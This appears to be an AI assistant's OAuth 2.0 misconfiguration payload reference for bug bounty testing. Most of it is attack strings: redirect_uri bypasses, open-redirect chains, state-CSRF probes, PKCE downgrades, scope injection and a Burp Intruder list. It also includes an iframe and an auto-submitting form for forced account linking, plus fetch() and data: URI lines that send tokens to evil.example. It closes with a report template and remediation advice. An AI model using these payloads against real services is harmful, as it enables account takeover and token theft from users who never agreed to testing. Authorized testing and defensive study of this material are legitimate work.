Here is the **OAuth 2.0 Misconfiguration payload, test-case, and bug-bounty reference** in English, using the same grouped plain-text format as the previous lists. Replace `TARGET`, `evil.example`, `ATTACKER`, `COLLABORATOR_DOMAIN`, and `<code>` with your own values. OAuth bugs are consistently among the **highest-paying account-takeover vectors in bug bounty** — every B2B SaaS has an OAuth surface, and most implement it wrong.

**Core rule before testing:** a finding is not complete when `redirect_uri=https://evil.example` returns an error. You must demonstrate **authorization code or token delivery to an attacker-controlled destination**, **forced account binding via missing `state`**, **privilege escalation via scope creep**, or **token theft via a chained open redirect**. Enumerate the full flow first (`/.well-known/openid-configuration`, `/authorize`, `/token`, `/userinfo`, `/jwks.json`), capture `client_id`, `redirect_uri`, `state`, `scope`, `response_type`, and `code_challenge`, then apply the matching bypass class.

---

## 1. Flow Mapping and Recon — Baseline

Before forging anything, map the OAuth/OIDC surface. OIDC discovery is the single highest-yield recon request.

**Discovery endpoints:**

```text
/.well-known/openid-configuration
/.well-known/oauth-authorization-server
/oauth2/v1/certs
/jwks.json
/.well-known/jwks.json
```

**Discovery commands:**

```bash
curl -s https://TARGET/.well-known/openid-configuration | jq
curl -s https://TARGET/.well-known/oauth-authorization-server | jq '.code_challenge_methods_supported'
```

Expected output for PKCE support:

```text
["S256"]                  → good (only secure method)
["S256","plain"]          → vulnerable (plain exposes verifier)
[] or null                → PKCE optional or absent
```

**Parameters to capture in every authorization request:**

```text
client_id
redirect_uri
response_type
response_mode
scope
state
nonce
code_challenge
code_challenge_method
prompt
display
login_hint
id_token_hint
resource
audience
```

**Client secret leakage recon (search public assets):**

```bash
grep -r "client_id\|client_secret" ./downloaded_assets/
rg -n 'REACT_APP_.*SECRET|VITE_.*SECRET|NEXT_PUBLIC_.*SECRET|client_secret\s*[:=]\s*["\x27]'
```

Source: Decepticon OAuth flow mapping; OIDC discovery and PKCE method check; client secret search in JS bundles; parameter checklist.

---

## 2. `redirect_uri` Bypass — The #1 OAuth Bug Class

The authorization server validates `redirect_uri` against a whitelist, but the regex or matching logic is too loose. The goal is **code or token delivery to an attacker-controlled destination**.

### 2a. Path traversal and suffix append

```text
https://TARGET/callback/../../evil.example
https://TARGET/oauth-callback/../evil.example
https://TARGET/oauth-callback/../post?postId=1
https://TARGET/callback/..%2f..%2fevil.example
https://TARGET/callback/%2e%2e/%2e%2e/evil.example
```

PortSwigger’s open-redirect lab confirms `redirect_uri` accepts `/../` path traversal sequences appended to the default value.

### 2b. Subdomain wildcard bypass

When the server matches `*.target.com`:

```text
https://target.com.evil.example/cb
https://target.com.attacker.example/cb
https://sub.target.com.evil.example/cb
https://eviltarget.com/cb
https://attacker-target.com/cb
```

### 2c. Userinfo and `@` confusion

```text
https://target.com@evil.example/cb
https://evil.example@target.com/cb
https://target.com:password@evil.example/cb
```

### 2d. Fragment and hash confusion

```text
https://target.com/cb#@evil.example
https://evil.example#https://target.com/cb
https://target.com/cb#evil.example
```

### 2e. Localhost and loopback allowlist

```text
http://localhost:1337
http://127.0.0.1:8080/callback
http://[::1]:8080/callback
http://localhost.evil.example/cb
```

### 2f. Scheme and protocol bypass

```text
http://target.com/cb            (when https:// is required)
https://target.com%2Fcallback%2F@evil.example
data:text/html,<script>location='https://evil.example/?c='+location.hash</script>
javascript:alert(document.domain)
```

### 2g. Open-redirect chaining on a whitelisted host

The AS validates a **trusted domain** that itself has an open redirect. The chain delivers the code/token to the attacker:

```text
redirect_uri=https://target.com/redirect?next=https://evil.example
redirect_uri=https://target.com/known-redirect?to=evil.example
redirect_uri=https://TARGET/oauth-callback/../post/next?path=https://evil.example
redirect_uri=https://accounts.google.com/BackToAuthSubTarget?next=https://evil.example
```

PortSwigger’s open-redirect lab uses exactly this pattern: `redirect_uri=../post/next?path=https://attacker.com` → authorization redirects to `/post/next?path=attacker.com#token` → open redirect forwards to `attacker.com?token=xxx`. A **DEV.to report paid $15K** for this chain; HackerOne #2828499 ($) and #2812583 (Tumblr) are related.

### 2h. CRLF injection in `redirect_uri`

```text
redirect_uri=https://target.com/callback%0d%0aLocation:%20https://evil.example
```

HackerOne #2147132 (Mozilla Bugzilla) confirms CRLF header injection via `redirect_uri`.

### 2i. Path-encoded bypass of a redirect fix

```text
https://target.com/..//logout?redirect=https://evil.example
```

HackerOne #3599248 (lovable.dev) bypassed a naive `^/logout` allowlist with `/..//` path traversal.

Source: Decepticon redirect_uri bypass table; PortSwigger open-redirect lab; HackerOne bounty patterns.

**Confirmation gate:** a `redirect_uri` that reflects your input but does **not** deliver the code/token is a low-severity validation issue. Re-send with `response_type=code` (or `token`) and confirm the `Location` header or fragment contains `code=` / `access_token=` **at your attacker origin**.

---

## 3. Missing or Weak `state` — OAuth CSRF and Account Binding

`state` is the CSRF token of the OAuth flow. If it is **absent, static, predictable, or never verified**, an attacker can complete the OAuth dance with **their own** provider account, capture the code, and feed it into the **victim’s** session via a forged callback. The victim ends up logged into the attacker’s account, and any data they enter lands in the attacker’s account.

### 3a. Detection — state probes

```text
GET /authorize?response_type=code&client_id=...&redirect_uri=https://target.com/cb&state=
GET /authorize?response_type=code&client_id=...&redirect_uri=https://target.com/cb&state=1
GET /authorize?response_type=code&client_id=...&redirect_uri=https://target.com/cb&state=test
GET /authorize?response_type=code&client_id=...&redirect_uri=https://target.com/cb&state=1234567890
GET /authorize?response_type=code&client_id=...&redirect_uri=https://target.com/cb&state=0000000000
GET /authorize?response_type=code&client_id=...&redirect_uri=https://target.com/cb
```

**Common predictable state values to try:**

```text
state=1
state=test
state=1234567890
state=0000000000
state=csrf
state=csrf_token
state=token
state=oauth_state
```

Source: Decepticon state weakness probes; OAuth state attack common-value list.

### 3b. Forced profile linking PoC (account takeover via `state` absence)

When the application supports “attach social profile” and the linking flow lacks `state`:

```text
1. Attacker completes OAuth with their own social account.
2. Attacker intercepts GET /oauth-linking?code=ATTACKER_CODE and drops it.
3. Attacker delivers the URL to the victim:
```

```html
<iframe src="https://target.example.com/oauth-linking?code=ATTACKER_CODE"></iframe>
```

```text
4. Victim's browser loads the iframe → the victim's account is linked to the attacker's social profile.
5. Attacker logs in as the victim via "Log in with social media".
```

Source: redcat OAuth attack reference — forced profile linking with iframe PoC.

### 3c. Login CSRF via attacker code injection

```html
<form action="https://TARGET/oauth/callback" method="POST">
  <input name="code" value="ATTACKER_AUTH_CODE">
  <input name="state" value="ATTACKER_STATE">
</form>
<script>document.forms[0].submit()</script>
```

Source: payloadplayground OAuth CSRF pattern.

---

## 4. PKCE Downgrade and Bypass

PKCE protects authorization codes from interception. If the AS **does not enforce** PKCE when `code_challenge` is absent, or accepts `plain` instead of `S256`, the protection is bypassed.

### 4a. Remove `code_challenge` entirely (PKCE downgrade)

```text
GET /authorize?response_type=code&client_id=mobile-app&redirect_uri=https://target.com/cb
```

(no `code_challenge` or `code_challenge_method`)

Then exchange the stolen code **without** `code_verifier`:

```http
POST /token
client_id=mobile-app&code=<stolen_code>&grant_type=authorization_code
```

If the server falls back to non-PKCE flow, the stolen code exchanges successfully. **CVE-2024-23647 (Authentik), CVE-2024-22258 (Spring Authorization Server), Cloudflare CVE-2025-4144** are documented PKCE downgrade cases.

### 4b. `S256` → `plain` downgrade

```text
GET /authorize?...&code_challenge_method=S256&code_challenge=<S256_CHALLENGE>
```

Switch to:

```text
GET /authorize?...&code_challenge_method=plain&code_challenge=plain_verifier_12345
```

With `plain`, the `code_challenge` **is** the `code_verifier` — predictable and reusable.

### 4c. Attacker-controlled `code_challenge`

If the AS accepts a `code_challenge` supplied by the attacker (e.g., via iframe SSO), the attacker supplies **their own** challenge, captures the code, and exchanges it with their own verifier.

Source: Decepticon PKCE downgrade; RFC 9700 PKCE downgrade section; S256→plain downgrade technique.

---

## 5. Scope Upgrade and Incremental Authorization Abuse

When the token exchange accepts a **new `scope` parameter** that was not in the original authorization request, the AS may issue a token with **upgraded privileges**.

### 5a. Scope creep at token exchange

Original auth request:

```text
GET /authorize?...&scope=openid%20email
```

Token exchange adds extra scope:

```http
POST /token
code=<code>&grant_type=authorization_code&scope=openid%20email%20profile%20admin
```

If the server does not validate the requested scope against the original authz request, it may issue a token including `profile` or `admin`.

### 5b. Scope injection payloads

```text
scope=read write admin
scope=openid profile email admin
scope=openid%20profile%20email%20admin
scope=read+write+admin
scope=*
scope=all
```

Source: Decepticon scope creep probes (`scope=read write admin`); redcat scope upgrade at token exchange.

### 5c. Incremental auth abuse

If the provider supports incremental authorization and the refresh token is **not bound** to the originally granted scope set:

```text
POST /token
grant_type=refresh_token&refresh_token=<RT>&scope=admin
```

If the server issues a refreshed token with a **union** of scopes without re-verifying the original grant, privilege is upgraded.

---

## 6. Response Type and Response Mode Confusion (“Dirty Dancing”)

Frans Rosén’s **“dirty dancing”** technique switches `response_type` and `response_mode` to move the code from the query string into the **fragment**, where callback validation may not apply and third-party JS reading `location.hash` can steal it.

### 6a. `response_type` switching

```text
response_type=code
response_type=token
response_type=code,id_token
response_type=code token
response_type=token id_token
response_type=id_token
response_type=code,id_token token
```

### 6b. `response_mode` switching

```text
response_mode=query
response_mode=fragment
response_mode=form_post
response_mode=web_message
```

**Exploit shape:**

```text
GET /authorize?response_type=code,id_token&response_mode=fragment&client_id=...&redirect_uri=https://target.com/cb
```

The code lands in `#code=...` instead of `?code=...`, bypassing query-parameter callback validation. If any third-party script on the callback page reads `location.hash`, the code is exfiltrated.

### 6c. Fragment re-attachment attack

RFC 9700 notes that if the `Location` header of a redirect **does not contain a fragment**, the user agent **re-attaches the fragment** from the previous URL. This can circumvent even narrow `redirect_uri` patterns.

Source: Detectify dirty-dancing research; RFC 9700 fragment re-attachment; response_mode downgrade reports.

---

## 7. Implicit Flow — Token in Fragment and Parameter Impersonation

Implicit flow returns the token in the **URL fragment** (`#access_token=...`). It is deprecated in OAuth 2.1 due to inherent exposure.

### 7a. Token leakage via fragment

If the callback page has XSS, or any third-party script reads `location.hash`, the access token is exfiltrated:

```javascript
fetch('https://evil.example/?t='+encodeURIComponent(location.hash))
```

### 7b. Parameter impersonation — trusting browser-submitted identity

In implicit flow, the client POSTs user-identifying data (email, user ID) to its backend **alongside** the token. If the server trusts the POST body without verifying the token against `/userinfo`, the attacker changes the email to the victim’s:

```json
{"token":"<attacker-token>","email":"victim@target.example"}
```

If the backend creates a session for the victim’s email without checking that the token belongs to that email, authentication is bypassed.

Source: redcat implicit flow parameter manipulation; implicit token fragment exposure.

---

## 8. `response_mode=fragment` and `form_post` Downgrade

If the AS **allows the attacker to choose** `response_mode=fragment` for a confidential client that should use `query` or `form_post`, the code is placed in a fragment where the backend cannot receive it — but an attacker script can.

```text
GET /authorize?...&response_mode=fragment&client_id=confidential-client&redirect_uri=https://target.com/cb
```

Source: IETF OAuth WG discussion confirms `response_mode=fragment` can be switched for a confidential client when the AS does not enforce the mode.

---

## 9. `client_secret` Leakage and Misuse

### 9a. `client_secret` in front-end assets

```bash
grep -r "client_secret" ./downloaded_js/
rg -n 'REACT_APP_.*SECRET|VITE_.*SECRET|NEXT_PUBLIC_.*SECRET' -g '*.env*'
```

If a **confidential client’s** `client_secret` is shipped to the browser, the client is effectively **public** — any attacker can exchange codes for tokens.

### 9b. `client_secret` leak via malicious `token_endpoint`

If the application allows configuring `token_endpoint` and does **not** validate it, pointing it at an attacker server causes the client to send its `client_secret` and authorization code to the attacker:

```text
POST /token
token_endpoint=https://evil.example/token
```

Flowise CVE-2026 (OAuth2 credential-forwarding SSRF) documents exactly this: the `token_endpoint` is used without validation, leaking the `client_secret`.

Source: client secret search patterns; Flowise OAuth2 SSRF case; Basecamp HackerOne report on secret rendering.

---

## 10. `redirect_uri` Validation Bypass via `localhost` and Custom Schemes

### 10a. Loopback allowlist

```text
redirect_uri=http://localhost:1337
redirect_uri=http://127.0.0.1:8080/callback
redirect_uri=http://[::1]:8080/callback
redirect_uri=http://localhost.evil.example/cb
```

### 10b. Mobile custom scheme races

Android apps registering `<intent-filter android:scheme="com.example.app">` and iOS URL types can be impersonated by a malicious app declaring the **same scheme**. Without Universal Links / App Links, the OS picks the first match.

### 10c. `data:` URI as `redirect_uri`

```text
redirect_uri=data:text/html,<script>location='https://evil.example/?c='+location.hash</script>
```

Rare, but when accepted, token theft is immediate.

Source: Decepticon localhost/data URI bypass; custom scheme race documentation.

---

## 11. Browser Swapping and Code Replay

### 11a. Browser swapping (SySS Jonas Primbs)

The attacker initiates the flow in **their own** browser, captures the **incomplete** URL (without the final callback), and sends it to the victim. The victim’s browser completes the flow, the code is issued, the client **rejects the state mismatch** but **does not invalidate the code** — the attacker then exchanges the code.

### 11b. Code reuse / replay

If the AS does **not invalidate codes after first exchange**, a captured code (via Referer, IDOR, logs) can be exchanged again in the attacker’s session.

**Detection probe:** exchange the same code twice and check whether the second exchange returns a token.

Source: SySS browser swapping; Decepticon code reuse section.

---

## 12. Referer Leak of Authorization Code

If the callback page loads third-party resources **after** the code appears in the URL, the `Referer` header leaks the code to external domains.

**Detection:** capture the callback request, inspect `Referer` on subsequent resource loads. If `Referer` contains `?code=`, the code leaks.

Source: Decepticon Referer leak section.

---

## 13. Real Bug Bounty and CVE-Derived Payloads

**Traccar CVE-2026-25649 — OIDC `redirect_uri` not validated against whitelist:** attackers steal authorization codes by setting `redirect_uri=https://attacker.com/callback`.

**CVE-2026-54072 — Authorizer open redirect leaks OAuth2 tokens via unvalidated `redirect_uri`:** token leakage through the open-redirect chain.

**DEV.to open-redirect chain — $15K paid:** `redirect_uri=https://target.com/redirect?next=https://attacker.com` → 302 chain → token delivered to attacker.

**HackerOne #2828499 (open redirect via Host header) / #2812583 (Tumblr `redirect_to` Low → escalated):** open-redirect-on-whitelisted-host patterns.

**HackerOne #2147132 (Mozilla Bugzilla CRLF header injection via `redirect_uri`):** CRLF in `redirect_uri` injects a `Location` header.

**HackerOne #3599248 (lovable.dev `/..//` path traversal bypass of open redirect fix):** naive allowlist bypass.

**Flowise OAuth2 credential-forwarding SSRF:** unvalidated `token_endpoint` leaks `client_secret` and tokens.

**CVE-2024-23647 (Authentik) / CVE-2024-22258 (Spring Authorization Server) / Cloudflare CVE-2025-4144:** PKCE downgrade cases.

**Frans Rosén dirty dancing (Detectify Labs, 2022):** `response_type=code,id_token&response_mode=fragment` — replicated against multiple Fortune 500 programs.

**SySS browser swapping (2025):** incomplete-URL delivery → state mismatch rejected but code not invalidated.

**Trace37 PKCE bypass via attacker-controlled URL (2026):** iframe SSO + attacker `code_challenge` + MessagePort code capture.

**Grab partner-api H1 #3631550:** `null` Origin reflected with credentials on an OAuth endpoint.

Source: CVE and HackerOne references above.

---

## 14. Burp Intruder Payload List — Direct Load

Load these lines into Intruder’s Simple list, targeting the **`redirect_uri`**, **`state`**, **`scope`**, **`response_type`**, and **`response_mode`** parameters on `/authorize` and `/token`. Use `Grep - Match` rules: `Location:.*evil`, `code=`, `access_token=`, `COLLABORATOR`, `200 OK`.

**`redirect_uri` payloads:**

```text
https://evil.example/cb
https://evil.example
//evil.example/cb
https://TARGET/callback/../../evil.example
https://TARGET/oauth-callback/../evil.example
https://TARGET/oauth-callback/../post?postId=1
https://TARGET/callback/..%2f..%2fevil.example
https://TARGET/callback/%2e%2e/%2e%2e/evil.example
https://target.com.evil.example/cb
https://target.com.attacker.example/cb
https://sub.target.com.evil.example/cb
https://eviltarget.com/cb
https://attacker-target.com/cb
https://target.com@evil.example/cb
https://evil.example@target.com/cb
https://target.com:password@evil.example/cb
https://target.com/cb#@evil.example
https://evil.example#https://target.com/cb
https://target.com/cb#evil.example
http://localhost:1337
http://127.0.0.1:8080/callback
http://[::1]:8080/callback
http://localhost.evil.example/cb
http://target.com/cb
https://target.com%2Fcallback%2F@evil.example
data:text/html,<script>location='https://evil.example/?c='+location.hash</script>
javascript:alert(document.domain)
redirect_uri=https://target.com/redirect?next=https://evil.example
redirect_uri=https://target.com/known-redirect?to=evil.example
redirect_uri=https://TARGET/oauth-callback/../post/next?path=https://evil.example
redirect_uri=https://accounts.google.com/BackToAuthSubTarget?next=https://evil.example
redirect_uri=https://target.com/callback%0d%0aLocation:%20https://evil.example
https://target.com/..//logout?redirect=https://evil.example
```

**`state` payloads:**

```text
state=
state=1
state=test
state=1234567890
state=0000000000
state=csrf
state=csrf_token
state=token
state=oauth_state
```

**`scope` payloads:**

```text
scope=read write admin
scope=openid profile email admin
scope=openid%20profile%20email%20admin
scope=read+write+admin
scope=*
scope=all
```

**`response_type` / `response_mode` payloads:**

```text
response_type=token
response_type=code,id_token
response_type=code token
response_type=token id_token
response_type=id_token
response_type=code,id_token token
response_mode=query
response_mode=fragment
response_mode=form_post
response_mode=web_message
```

**PKCE payloads:**

```text
code_challenge_method=plain
code_challenge=plain_verifier_12345
(omit code_challenge entirely)
(omit code_verifier at /token)
```

**Intruder strategy:** first send the baseline `redirect_uri=https://evil.example` and check for a `Location` header pointing to your domain. If blocked, switch to the path-traversal and open-redirect-chain blocks. On `/authorize`, sweep `state=` and `response_type`/`response_mode` combinations in the same request. **Do not cycle through all payloads blindly** — the error message or `Location` behavior tells you which validation logic is in place. For `/token`, focus on `scope` injection and PKCE omission. For `client_secret` leakage, use the grep patterns in Section 9 rather than Intruder.

---

## 15. Final Report Template

**Title**
OAuth 2.0 `[redirect_uri bypass / missing state / PKCE downgrade / scope creep / token theft via open redirect]` in `[endpoint]` leading to `[account takeover / authorization code theft / privilege escalation]`

**Severity**
`[Critical / High]` — token/code theft with ATO impact is Critical; missing `state` alone without a demonstrated binding attack is Medium at best.

**Summary**
The OAuth 2.0 implementation at `[endpoint]` `[does not validate redirect_uri against an exact allowlist / does not verify the state parameter / does not enforce PKCE / accepts elevated scope at token exchange / chains to an open redirect on a trusted domain]`. An attacker can `[steal authorization codes or tokens / force account binding / escalate privileges]`.

**Affected Asset**
- Authorization endpoint: `https://[target]/authorize`
- Token endpoint: `https://[target]/token`
- Vulnerable parameter: `[redirect_uri / state / scope / response_type / response_mode]`
- Attack class: `[redirect_uri bypass / state CSRF / PKCE downgrade / scope creep / dirty dancing / open-redirect chain / CRLF injection]`
- Confirmation channel: `[Location header to attacker origin / code in fragment / forced binding / elevated token scope]`

**Steps to Reproduce**
1. Capture a normal authorization request and note `client_id`, `redirect_uri`, `state`, `scope`, `response_type`.
2. Inject the bypass payload from the matching section above.
3. Confirm the `Location` header or fragment delivers `code=` or `access_token=` to `evil.example`.
4. For state attacks, deliver the forged callback to a victim and confirm account binding or login CSRF.
5. For scope creep, exchange the token with the elevated `scope` and confirm the token grants the additional privilege.

**Impact**
- Account takeover via authorization code or token theft.
- Forced linking of attacker’s social profile to victim’s account.
- Login CSRF — victim operates inside attacker’s account.
- Privilege escalation via scope creep or elevated token.
- Client secret leakage if the `client_secret` is shipped to the browser or sent to an unvalidated `token_endpoint`.

**Remediation**
- Validate `redirect_uri` by **exact string match** against a pre-registered allowlist; do not use regex, prefix, or suffix matching.
- Reject path traversal, `@` userinfo, fragments, and CRLF in `redirect_uri`.
- Enforce a **per-session, unpredictable `state`** parameter and verify it on callback.
- Make PKCE **mandatory** for all public clients; reject `plain` and reject flows with missing `code_challenge`.
- Do not allow `scope` to be upgraded at token exchange beyond the original authorization request.
- Do not allow `response_type` or `response_mode` to be changed by the client when the AS has a registered default.
- Never ship `client_secret` to the browser; treat any client with an exposed secret as public.
- Validate `token_endpoint` and all OAuth metadata URLs against a strict allowlist.

**References**
- PortSwigger Web Security Academy: OAuth 2.0 authentication vulnerabilities (6 labs).
- RFC 9700: OAuth 2.0 Security Best Current Practice.
- HackTricks: OAuth to Account Takeover.
- HackerOne: #2147132, #2828499, #2812583, #3599248.
- CVE-2026-25649 (Traccar), CVE-2026-54072 (Authorizer), CVE-2024-23647 (Authentik), CVE-2024-22258 (Spring Authorization Server), Cloudflare CVE-2025-4144.
- Detectify Labs dirty dancing research; SySS browser swapping research.


**Sources used for this reference**
Decepticon OAuth skill (redirect_uri bypass table, state CSRF, PKCE downgrade, code reuse, scope creep, ATO chains); PortSwigger OAuth open-redirect lab and account-hijacking lab; hunt-oauth skill (crown-jewel targets, attack surface signals, regex leak patterns); redcat OAuth attack techniques reference (implicit flow parameter manipulation, missing state forced linking, redirect_uri hijacking); OIDC discovery and PKCE method checks; HackerOne bounty patterns (#2147132, #2828499, #2812583, #3599248, DEV.to $15K); Detectify dirty dancing research; SySS browser swapping; RFC 9700 PKCE downgrade and fragment re-attachment sections; Flowise OAuth2 SSRF case; Traccar CVE-2026-25649; Authorizer CVE-2026-54072; PKCE downgrade CVE set (CVE-2024-23647, CVE-2024-22258, CVE-2025-4144); client secret leakage search patterns; response_mode downgrade IETF discussion.
